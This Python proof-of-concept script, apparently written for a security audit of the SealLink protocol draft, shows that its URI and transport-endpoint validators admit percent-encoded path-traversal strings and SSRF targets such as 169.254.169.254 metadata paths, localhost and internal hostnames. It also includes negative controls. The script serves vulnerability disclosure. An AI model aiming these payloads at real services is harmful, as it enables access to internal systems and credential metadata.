#!/usr/bin/env python3
"""
PoC for H-03 [Class I — HIGH]: SPEC-01 §7 Step 9b.2 Transport Endpoint & LocatorUri
SSRF / Percent-Encoded Path-Traversal Bypasses on unmodified SealLink v1.0.0-draft.27 (bff37882).

Citations:
  - spec/SPEC-01-wire-and-crypto.md §7 Step 9b.2 (L234-241)
  - registry/locator-schemes.json (L28-42)
  - tools/seallink_ref.py _is_safe_authority_path (L5528-5539), validate_locator_uri (L5958-5980)
  - tools/seallink_verifier.py _validate_transport_endpoint (L419-461)
"""

from __future__ import annotations

import seallink_ref as sl
import seallink_verifier as sv


def _card_with(v: sv.Tier1Verifier, *, links=None, transports=None, relays=None) -> tuple[bool, object]:
    card = {
        "type": "seallink-card/1",
        "network": v.pinned_network,
        "name": "id/alice",
        "seq": 1,
        "kind": "person",
        "display": "Alice",
        "transports": transports or [],
        "relays": relays or [],
        "role": "dev",
        "contact": "alice@example.org",
        "replaces": 0,
    }
    if links is not None:
        card["links"] = links
    return v.verify_wire_bytes(sl.jcs_encode(card))


def main() -> None:
    assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema must be enabled"
    v = sv.Tier1Verifier(require_jsonschema=True)

    # --- Positive Exploit 1: Percent-encoded %2F / %5C traversal admitted end-to-end via verify_wire_bytes ---
    traversal_uris = [
        "https://example.com/..%2fadmin",
        "https://example.com/%2e%2e%2fsecret",
        "https://example.com/a%2f..%2fb",
        "https://example.com/a%2f%2fb",
        "https://example.com/a%5c..%5cb",
        "custom://example.com/..%2fadmin",
    ]
    for u in traversal_uris:
        assert sl.validate_locator_uri(u) is True, f"Expected traversal bypass for {u}"
        ok, res = _card_with(v, links=[{"label": "x", "url": u}])
        assert ok is True, f"Expected wire ADMIT for card link {u}, got {res}"

    for tr, ep in (
        ("https", "https://example.com/..%2fadmin"),
        ("ssh", "ssh://example.com/..%2fetc/passwd"),
        ("nostr", "wss://example.com/..%2fws"),
    ):
        assert sv._validate_transport_endpoint(tr, ep) is True
        ok, res = _card_with(v, transports=[{"transport": tr, "address": ep}])
        assert ok is True, f"Expected wire ADMIT for transport ({tr}, {ep}), got {res}"
    print("PASS [positive-1]: Percent-encoded %2F/%5C traversal URIs admitted across https/wss/ssh/custom LocatorUri & transport endpoints (full verify_wire_bytes ADMIT)")

    # --- Positive Exploit 2: Opaque-scheme internal IP / non-public host smuggling ---
    opaque_ep_bypasses = [
        ("matrix", "matrix:169.254.169.254/latest/meta-data"),
        ("matrix", "custom:127.0.0.1/admin"),
        ("matrix", "localhost:http"),
        ("matrix", "meta.internal:/admin"),
    ]
    for tr, ep in opaque_ep_bypasses:
        assert sv._validate_transport_endpoint(tr, ep) is True
        ok, res = _card_with(v, transports=[{"transport": tr, "address": ep}])
        assert ok is True, f"Expected wire ADMIT for transport ({tr}, {ep}), got {res}"

    opaque_loc_bypasses = [
        "foo:127.0.0.1:80",
        "foo:169.254.169.254/latest/meta-data",
        "localhost:http",
        "meta.internal:admin",
        "custom://instance-data/latest",
        "custom://kubernetes/api",
    ]
    for u in opaque_loc_bypasses:
        assert sl.validate_locator_uri(u) is True
        ok, res = _card_with(v, links=[{"label": "ssrf", "url": u}])
        assert ok is True, f"Expected wire ADMIT for locator {u}, got {res}"
    # Standalone validate_locator_uri also admits leading single '/' ('meta.internal:/admin'), caught only by Step 8 LocatorUri schema:
    assert sl.validate_locator_uri("meta.internal:/admin") is True
    assert _card_with(v, links=[{"label": "ssrf", "url": "meta.internal:/admin"}]) == (False, "WIRE_MEMBER")
    print("PASS [positive-2]: Opaque-scheme internal IP/non-public host smuggling & unlisted cloud hosts (instance-data, kubernetes) admitted end-to-end via verify_wire_bytes")

    # --- Negative Control: Literal dot-segment traversal, %2e%2e/, loopback IP, & magnet x.pe are refused WIRE_STRING ---
    for blocked in (
        "https://example.com/../admin",
        "https://example.com/%2e%2e/admin",
        "https://127.0.0.1/admin",
        "custom://metadata/latest",
        "magnet:?xt=urn:btmh:1220" + "a" * 64 + "&x.pe=127.0.0.1:6881",
    ):
        assert sl.validate_locator_uri(blocked) is False
        ok, code = _card_with(v, links=[{"label": "bad", "url": blocked}])
        assert ok is False and code == "WIRE_STRING", f"Control {blocked} expected WIRE_STRING, got {(ok, code)}"
    print("PASS [negative-control]: Literal '../', '%2e%2e/', '127.0.0.1', 'custom://metadata/latest', and 'magnet:...&x.pe=' are refused WIRE_STRING")


if __name__ == "__main__":
    main()
